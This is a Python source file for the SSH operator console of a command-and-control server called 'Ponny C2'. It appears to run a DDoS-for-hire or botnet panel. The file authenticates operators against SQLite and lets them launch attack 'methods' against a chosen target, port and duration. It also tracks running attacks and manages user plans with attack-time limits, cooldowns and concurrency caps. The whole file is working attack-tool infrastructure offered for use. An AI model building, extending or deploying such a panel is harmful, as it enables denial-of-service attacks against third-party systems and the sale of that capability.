"""
server/cnc_ssh_server.py
Custom Ponny C2 SSH server based on Paramiko ServerInterface.

Authentication: validates username/password directly against SQLite.
The user does NOT need to exist on the operating system.
Does not provide an OS shell. Only opens the internal CNC console.
"""

import os
import socket
import threading
import signal
import time
import datetime

import paramiko

from services.user_service import UserService
from services.method_service import MethodService
from services.attack_service import AttackService
from services.log_service import LogService
from repositories.ongoing_repository import OngoingRepository
from services.title_service import TitleService
from views.console_view import PONNY_BANNER, SEPARATOR

_BASE_DIR     = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
HOST_KEY_PATH = os.path.join(_BASE_DIR, "data", "cnc_host_key")

SEP      = "═" * 55
SEP_THIN = "─" * 55

_ANSI_CLEAR       = "\033[2J\033[H"
_ANSI_ALT_ENTER   = "\033[?1049h"
_ANSI_ALT_EXIT    = "\033[?1049l"

HELP_USER = [
    ("methods",                      "List available methods"),
    ("ongoing",                      "View own ongoing actions"),
    ("logs",                         "View own log history"),
    (".method target [port] [time]", "Execute method"),
    ("clear / cls",                  "Clear screen"),
    ("logout / exit",                "Logout"),
    ("help",                         "Show help"),
]
HELP_ADMIN = HELP_USER + [
    ("register",                     "Register new user"),
    ("users",                        "List registered users"),
    ("plan [--user <id>]",           "View plan (admin can view others)"),
    ("edit <id> [key val...]",       "Edit user (max_time, cooldown, max_conn, active, username, password)"),
    ("delete <id>",                  "Delete user"),
]

# ─── Window resize event ───
_resize_event = threading.Event()

def _sigwinch_handler(signum, frame):
    _resize_event.set()

try:
    signal.signal(signal.SIGWINCH, _sigwinch_handler)
except AttributeError:
    pass

class _CNCServerInterface(paramiko.ServerInterface):
    _failed_attempts: dict[str, dict] = {}
    _failed_lock = threading.Lock()

    def __init__(self, ip: str = "0.0.0.0"):
        self._user_service = UserService()
        self.authenticated_user = None
        self.shell_event = threading.Event()
        self._ip = ip

    def check_auth_password(self, username, password):
        now = datetime.datetime.now(datetime.timezone.utc)
        with _CNCServerInterface._failed_lock:
            entry = _CNCServerInterface._failed_attempts.get(self._ip)
            if entry and entry.get("ban_until") and entry["ban_until"] > now:
                return paramiko.AUTH_FAILED

            user = self._user_service.login(username, password)
            if user:
                self.authenticated_user = user
                if self._ip in _CNCServerInterface._failed_attempts:
                    _CNCServerInterface._failed_attempts[self._ip]["count"] = 0
                return paramiko.AUTH_SUCCESSFUL

            if self._ip not in _CNCServerInterface._failed_attempts:
                _CNCServerInterface._failed_attempts[self._ip] = {"count": 0, "ban_until": None}
            entry = _CNCServerInterface._failed_attempts[self._ip]
            entry["count"] += 1
            count = entry["count"]
            if count >= 5:
                entry["ban_until"] = now + datetime.timedelta(minutes=15)

        delay = min(0.5 * count, 5.0)
        time.sleep(delay)
        return paramiko.AUTH_FAILED

    def check_channel_window_change_request(self, channel, width, height, pixelwidth, pixelheight):
        channel.resize_pty(width, height, pixelwidth, pixelheight)
        if hasattr(channel, 'window_resized_event'):
            channel.window_resized_event.set()
        return True

    def check_channel_shell_request(self, channel):
        self.shell_event.set()
        return True

    def check_channel_pty_request(self, channel, term, width, height, pixelwidth, pixelheight, modes):
        return True

    def check_channel_exec_request(self, channel, command):
        return False


class _CNCSSHConsole:
    def __init__(self, channel, current_user):
        self._channel = channel
        self._current_user = current_user
        self._users = UserService()
        self._logs = LogService()
        self._method_svc = MethodService()
        self._attack_svc = AttackService(self._method_svc)
        self._ongoing_repo = OngoingRepository()
        self._title_svc = TitleService()
        self._history = []
        
        transport = self._channel.get_transport()
        self._remote_version = transport.remote_version if transport else ""
        self._title_thread_running = False

    # ─── I/O ───
    def _send(self, text):
        if not text:
            return
        try:
            text = text.replace("\r\n", "\n").replace("\n", "\r\n")
            self._channel.sendall(text.encode("utf-8", errors="replace"))
        except Exception:
            pass

    def _writeln(self, text=""):
        self._send(text + "\r\n")

    def _write(self, text):
        self._send(text)

    def _ok(self, msg):   self._writeln(f"  [OK]    {msg}")
    def _err(self, msg):  self._writeln(f"  [ERROR] {msg}")
    def _info(self, msg): self._writeln(f"  [INFO]  {msg}")
    def _sep(self):       self._writeln(SEP)
    def _thin(self):      self._writeln(SEP_THIN)

    def _clear_screen(self):
        self._send(_ANSI_CLEAR)

    def _redraw_screen(self):
        """Redraws the entire screen (banner + status)."""
        self._clear_screen()
        self._banner()
        self._ok(f"Session started as '{self._current_user.username}' [{self._current_user.role}].")
        self._info("Type 'help' to see available commands.")
        self._writeln()

    def _readline(self, echo=True):
        line = ""
        cursor = 0
        history_idx = len(self._history)
        current_input = ""

        def redraw(old_cursor, new_line, new_cursor):
            if not echo:
                return
            if old_cursor > 0:
                self._send(f"\x1b[{old_cursor}D")
            self._send(new_line)
            self._send("\x1b[K")
            move_back = len(new_line) - new_cursor
            if move_back > 0:
                self._send(f"\x1b[{move_back}D")

        while True:
            try:
                data = self._channel.recv(1)
            except Exception:
                return None
            if not data:
                return None
            char = data.decode("utf-8", errors="replace")
            
            if char in ("\r", "\n"):
                self._send("\r\n")
                if line.strip() and echo and (not self._history or self._history[-1] != line):
                    self._history.append(line)
                return line
            elif char in ("\x7f", "\x08"):
                if cursor > 0:
                    old_cursor = cursor
                    line = line[:cursor-1] + line[cursor:]
                    cursor -= 1
                    redraw(old_cursor, line, cursor)
            elif char in ("\x03", "\x04"): # Ctrl+C, Ctrl+D
                self._send("\r\n")
                return None
            elif char == "\x1b":
                try:
                    c1 = self._channel.recv(1).decode("utf-8")
                    if c1 == "[":
                        c2 = self._channel.recv(1).decode("utf-8")
                        if c2 == "A": # Up
                            if history_idx > 0:
                                if history_idx == len(self._history):
                                    current_input = line
                                history_idx -= 1
                                old_cursor = cursor
                                line = self._history[history_idx]
                                cursor = len(line)
                                redraw(old_cursor, line, cursor)
                        elif c2 == "B": # Down
                            if history_idx < len(self._history):
                                history_idx += 1
                                old_cursor = cursor
                                if history_idx == len(self._history):
                                    line = current_input
                                else:
                                    line = self._history[history_idx]
                                cursor = len(line)
                                redraw(old_cursor, line, cursor)
                        elif c2 == "C": # Right
                            if cursor < len(line):
                                cursor += 1
                                if echo: self._send("\x1b[C")
                        elif c2 == "D": # Left
                            if cursor > 0:
                                cursor -= 1
                                if echo: self._send("\x1b[D")
                        else:
                            while not c2.isalpha():
                                c2 = self._channel.recv(1).decode("utf-8")
                except Exception:
                    pass
                continue
            else:
                old_cursor = cursor
                line = line[:cursor] + char + line[cursor:]
                cursor += 1
                redraw(old_cursor, line, cursor)

    def _ask(self, prompt):
        self._write(f"  >> {prompt}: ")
        return (self._readline(echo=True) or "").strip()

    def _ask_password(self, prompt="Password"):
        self._write(f"  >> {prompt}: ")
        return (self._readline(echo=False) or "").strip()

    # ─── Screens ───
    def _banner(self):
        self._writeln(SEPARATOR)
        self._send(PONNY_BANNER)
        self._writeln("                    P O N N Y   C 2")
        self._writeln("         Created by M A C H I N E - G U N - S A D O M Y")
        self._writeln(SEPARATOR)

    def _show_help(self):
        entries = HELP_ADMIN if self._current_user.is_admin() else HELP_USER
        self._sep()
        self._writeln("  HELP — Ponny C2")
        self._thin()
        self._writeln(f"  {'COMMAND':<35} DESCRIPTION")
        self._thin()
        for name, desc in entries:
            self._writeln(f"  {name:<35} {desc}")
        self._sep()

    def _list_methods(self):
        methods = self._method_svc.list_methods()
        self._writeln()
        self._writeln("  AVAILABLE METHODS")
        self._thin()
        if not methods:
            self._info("No methods loaded in methods.json.")
            self._sep()
            return
            
        from collections import defaultdict
        grouped = defaultdict(list)
        for m in methods:
            api_group = m.api_env_url.replace("_URL", "") if m.api_env_url else "LOCAL"
            grouped[api_group].append(m)
            
        box_width = 76
        for api_name, meths in grouped.items():
            title = f" [ {api_name} ] "
            top_line = "  ┌─" + title + "─" * (box_width - len(title) - 3) + "┐"
            self._writeln(top_line)
            for m in meths:
                desc = m.description[:53] if m.description else ""
                self._writeln(f"  │ {m.name_method:<18} {desc:<53} │")
            bottom_line = "  └" + "─" * (box_width - 2) + "┘"
            self._writeln(bottom_line)
            
        self._sep()

    def _show_ongoing(self):
        import datetime
        # Get all records visible to the user
        all_ongs = self._ongoing_repo.find_visible_for_user(self._current_user)

        # Filter only active attacks based on created_at and time
        ongs = []
        now = datetime.datetime.now(datetime.timezone.utc).replace(tzinfo=None)
        for o in all_ongs:
            if not o.created_at:
                continue
            try:
                created = datetime.datetime.strptime(o.created_at, "%Y-%m-%d %H:%M:%S")
                expires = created + datetime.timedelta(seconds=o.time)
                if now < expires:
                    ongs.append(o)
            except Exception as e:
                print(f"[WARN] Ongoing timestamp parse error: {e}")

        self._sep()
        self._writeln("  ONGOING ACTIONS")
        self._thin()
        if not ongs:
            self._info("No active ongoing actions.")
            self._sep()
            return

        self._writeln(f"  {'ID':<5} {'METHOD':<8} {'TARGET':<22} {'PORT':<6} {'TIME':<6} {'LAYER':<6} STATUS")
        self._thin()
        for o in ongs:
            # Override status for display purposes since it's actively running
            display_status = "RUNNING"
            self._writeln(
                f"  {o.id:<5} {o.name_method:<8} {o.target:<22} "
                f"{o.port:<6} {o.time:<6} {o.layer:<6} {display_status}"
            )
        self._sep()

    def _show_logs(self):
        logs = self._logs.get_logs(self._current_user)
        self._sep()
        self._writeln("  LOG HISTORY")
        self._thin()
        if not logs:
            self._info("No records.")
            self._sep()
            return
        self._writeln(f"  {'STATUS':<12} {'ACTION':<18} {'TARGET':<20} MESSAGE")
        self._thin()
        for log in logs:
            self._writeln(f"  [{log.status.upper():<10}] {log.action:<18} {log.target:<20} {log.message[:38]}")
        self._sep()

    def _users_list(self):
        users = self._users.list_users()
        self._sep()
        self._writeln("  REGISTERED USERS")
        self._thin()
        if not users:
            self._info("No registered users.")
            self._sep()
            return
        self._writeln(f"  {'ID':<5} {'USERNAME':<20} {'ROLE':<10} CREATED")
        self._thin()
        for u in users:
            self._writeln(f"  {u.id:<5} {u.username:<20} {u.role:<10} {u.created_at or ''}")
        self._sep()

    def _register(self):
        self._sep()
        self._writeln("  REGISTER NEW USER")
        self._thin()
        username = self._ask("Username")
        if not username:
            self._err("The username cannot be empty.")
            return
        password = self._ask_password("Password")
        if not password:
            self._err("The password cannot be empty.")
            return
        try:
            user = self._users.register(username, password)
            self._ok(f"User '{user.username}' created with role '{user.role}'.")
        except ValueError as e:
            self._err(str(e))

    def _run_method_command(self, raw):
        parts = raw[1:].split()
        if not parts:
            self._err("Syntax: .method target [port] [time]")
            return
        name_method = parts[0].lower()
        if len(parts) < 2:
            self._err(f"Missing target. Example: .{name_method} 192.168.1.10")
            return
        target = parts[1]
        port = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else None
        time_val = int(parts[3]) if len(parts) > 3 and parts[3].isdigit() else None
        method = self._method_svc.get_method(name_method)
        if not method:
            self._err("The entered method does not exist.")
            return
        credentials = None
        if method.type == "ssh":
            self._thin()
            self._info("CNC credentials to authorize the SSH probe:")
            ssh_user = self._ask("Username")
            ssh_pass = self._ask_password("Password")
            authorized = self._users.login(ssh_user, ssh_pass)
            if not authorized:
                self._err("SSH user not authorized in the DB.")
                return
            credentials = {"username": ssh_user, "password": ssh_pass}
        attack, error_msg = self._attack_svc.create(
            name_method=name_method,
            target=target,
            port=port,
            time=time_val,
            user_id=self._current_user.id,
            credentials=credentials
        )
        if attack:
            self._sep()
            self._ok("Attack sent to target...")
            self._sep()
        else:
            self._sep()
            self._err(f"Error to send attack: {error_msg}")
            self._sep()

    # ─── Title Updater ───
    def _update_title(self):
        try:
            title_seq = self._title_svc.generate_title_sequence(self._current_user, self._remote_version)
            self._send(title_seq)
        except Exception:
            pass

    def _title_updater(self):
        while self._title_thread_running:
            self._update_title()
            time.sleep(2)

    def _start_title_thread(self):
        if not self._title_thread_running:
            self._title_thread_running = True
            threading.Thread(target=self._title_updater, daemon=True).start()

    def _stop_title_thread(self):
        self._title_thread_running = False

    # ─── Main loop ───
    def run(self):
        self._start_title_thread()
        self._clear_screen()

        try:
            self._banner()
            self._ok(f"Session started as '{self._current_user.username}' [{self._current_user.role}].")
            self._info("Type 'help' to see available commands.")
            self._writeln()

            while True:
                # Check if the window was resized using get_pty_size()
                try:
                    current_size = self._channel.get_pty_size()
                    if not hasattr(self, '_last_size'):
                        self._last_size = current_size
                    elif current_size != self._last_size:
                        self._last_size = current_size
                        # Redraw screen
                        self._clear_screen()
                        self._banner()
                        self._ok(f"Session started as '{self._current_user.username}' [{self._current_user.role}].")
                        self._info("Type 'help' to see available commands.")
                        self._writeln()
                except Exception:
                    pass

                self._write(f"  [{self._current_user.username}]> ")
                raw = self._readline(echo=True)

                if raw is None:
                    break

                cmd = raw.strip()
                cmd_lower = cmd.lower()

                if not cmd:
                    continue
                
                informative_commands = {"help", "methods", "ongoing", "logs", "users", "register"}
                
                if cmd_lower in informative_commands:
                    self._clear_screen()
                    self._banner()

                if cmd_lower in ("exit", "logout"):
                    self._info("Session closed.")
                    break
                elif cmd_lower in ("clear", "cls"):
                    self._clear_screen()
                    self._banner()
                elif cmd_lower == "help":
                    self._show_help()
                elif cmd_lower == "methods":
                    self._list_methods()
                elif cmd_lower == "ongoing":
                    self._show_ongoing()
                elif cmd_lower == "logs":
                    self._show_logs()
                elif cmd_lower == "users":
                    if not self._current_user.is_admin():
                        self._err("You don't have permission to use this command.")
                    else:
                        self._users_list()
                elif cmd_lower == "register":
                    if not self._current_user.is_admin():
                        self._err("You don't have permission to use this command.")
                    else:
                        self._register()
                elif cmd_lower.startswith("plan"):
                    self._plan_cmd(raw)
                elif cmd_lower.startswith("edit"):
                    if not self._current_user.is_admin():
                        self._err("You don't have permission to use this command.")
                    else:
                        self._edit_cmd(raw)
                elif cmd_lower.startswith("delete"):
                    if not self._current_user.is_admin():
                        self._err("You don't have permission to use this command.")
                    else:
                        self._delete_cmd(raw)
                elif cmd_lower.startswith("."):
                    self._run_method_command(cmd)
                else:
                    self._err(f"Unknown command: '{cmd_lower}'. Type 'help'.")
        finally:
            self._stop_title_thread()

    def _plan_cmd(self, raw: str):
        parts = raw.split()
        target_user = self._current_user
        if "--user" in parts:
            if not self._current_user.is_admin():
                self._err("Only admins can view other users' plans.")
                return
            idx = parts.index("--user")
            if idx + 1 < len(parts):
                user_id_str = parts[idx + 1]
                if user_id_str.isdigit():
                    u = self._users.get_user(int(user_id_str))
                    if u:
                        target_user = u
                    else:
                        self._err("User not found.")
                        return
                else:
                    self._err("User ID must be an integer.")
                    return
            else:
                self._err("Missing user ID after --user.")
                return

        self._sep()
        self._writeln(f"  PLAN FOR USER: {target_user.username} (ID: {target_user.id})")
        self._thin()
        self._writeln(f"  Max Time: {target_user.max_time}s")
        self._writeln(f"  Cooldown: {target_user.cooldown}s")
        self._writeln(f"  Max Concurrent: {target_user.max_conn}")
        self._writeln(f"  Active: {'Yes' if target_user.active else 'No'}")
        self._sep()

    def _edit_cmd(self, raw: str):
        parts = raw.split()
        if len(parts) < 4 or len(parts) % 2 != 0:
            self._err("Syntax: edit <id> <key> <val> [<key> <val> ...]")
            return
        
        user_id_str = parts[1]
        if not user_id_str.isdigit():
            self._err("User ID must be an integer.")
            return
        
        user_id = int(user_id_str)
        kwargs = {}
        for i in range(2, len(parts), 2):
            key = parts[i]
            val = parts[i+1]
            if key in ("max_time", "cooldown", "max_conn"):
                if not val.isdigit():
                    self._err(f"Value for {key} must be an integer.")
                    return
                kwargs[key] = int(val)
            elif key == "active":
                kwargs[key] = val.lower() in ("1", "true", "yes", "on")
            elif key == "username":
                kwargs["username"] = val
            elif key == "password":
                import hashlib
                import os
                salt = os.urandom(16)
                dk = hashlib.pbkdf2_hmac("sha256", val.encode("utf-8"), salt, 100000)
                kwargs["password_hash"] = salt.hex() + ":" + dk.hex()
            else:
                self._err(f"Unknown plan key: {key}")
                return
        
        from repositories.user_repository import UserRepository
        repo = UserRepository()
        updated = repo.update_plan(user_id, **kwargs)
        if updated:
            self._ok(f"User {user_id} updated successfully.")
        else:
            self._err("Could not update user or user not found.")

    def _delete_cmd(self, raw: str):
        parts = raw.split()
        if len(parts) != 2:
            self._err("Syntax: delete <id>")
            return
        
        user_id_str = parts[1]
        if not user_id_str.isdigit():
            self._err("User ID must be an integer.")
            return
        
        user_id = int(user_id_str)
        if user_id == self._current_user.id:
            self._err("You cannot delete yourself.")
            return
            
        from repositories.user_repository import UserRepository
        repo = UserRepository()
        deleted = repo.delete_user(user_id)
        if deleted:
            self._ok(f"User {user_id} deleted successfully.")
        else:
            self._err("Could not delete user or user not found.")


class CNCSSHServer:
    def __init__(self, host="0.0.0.0", port=2222):
        self._host = host
        self._port = port
        self._host_key = self._load_or_generate_host_key()
        self._running = False
        self._sock = None

    def _load_or_generate_host_key(self):
        os.makedirs(os.path.dirname(HOST_KEY_PATH), exist_ok=True)
        if os.path.exists(HOST_KEY_PATH):
            return paramiko.RSAKey.from_private_key_file(HOST_KEY_PATH)
        print("[SSH-SRV] Generating RSA 2048 host key...")
        key = paramiko.RSAKey.generate(2048)
        key.write_private_key_file(HOST_KEY_PATH)
        print(f"[SSH-SRV] Host key saved at {HOST_KEY_PATH}")
        return key

    def start(self):
        self._sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._sock.bind((self._host, self._port))
        self._sock.listen(10)
        self._sock.settimeout(1.0)
        self._running = True
        print(f"[SSH-SRV] CNC Server listening on {self._host}:{self._port}")
        print(f"[SSH-SRV] Connect: ssh <user>@<IP> -p {self._port}")
        try:
            while self._running:
                try:
                    client, addr = self._sock.accept()
                except socket.timeout:
                    continue
                print(f"[SSH-SRV] Connection from {addr[0]}:{addr[1]}")
                threading.Thread(target=self._handle_client, args=(client, addr), daemon=True).start()
        except KeyboardInterrupt:
            pass
        finally:
            self.stop()

    def stop(self):
        self._running = False
        print("\n  [INFO] Stopping SSH server...")
        if self._sock:
            try:
                self._sock.close()
            except Exception:
                pass
            self._sock = None
        print("  [OK] SSH server stopped.")

    def _handle_client(self, client_sock, addr):
        transport = paramiko.Transport(client_sock)
        transport.add_server_key(self._host_key)
        server_if = _CNCServerInterface(ip=addr[0])
        try:
            transport.start_server(server=server_if)
        except paramiko.SSHException as e:
            print(f"[SSH-SRV] Negotiation failed ({addr[0]}): {e}")
            client_sock.close()
            return
        channel = transport.accept(20)
        if channel is None:
            print(f"[SSH-SRV] No channel ({addr[0]})")
            transport.close()
            return
        server_if.shell_event.wait(10)
        if not server_if.shell_event.is_set():
            print(f"[SSH-SRV] No shell request ({addr[0]})")
            channel.close()
            transport.close()
            return
        user = server_if.authenticated_user
        if not user:
            channel.close()
            transport.close()
            return
        print(f"[SSH-SRV] Session: {user.username} [{user.role}] from {addr[0]}")
        try:
            _CNCSSHConsole(channel, user).run()
        except Exception as e:
            print(f"[SSH-SRV] Session error ({user.username}): {e}")
        finally:
            channel.close()
            transport.close()
            print(f"[SSH-SRV] Closed: {user.username} ({addr[0]})")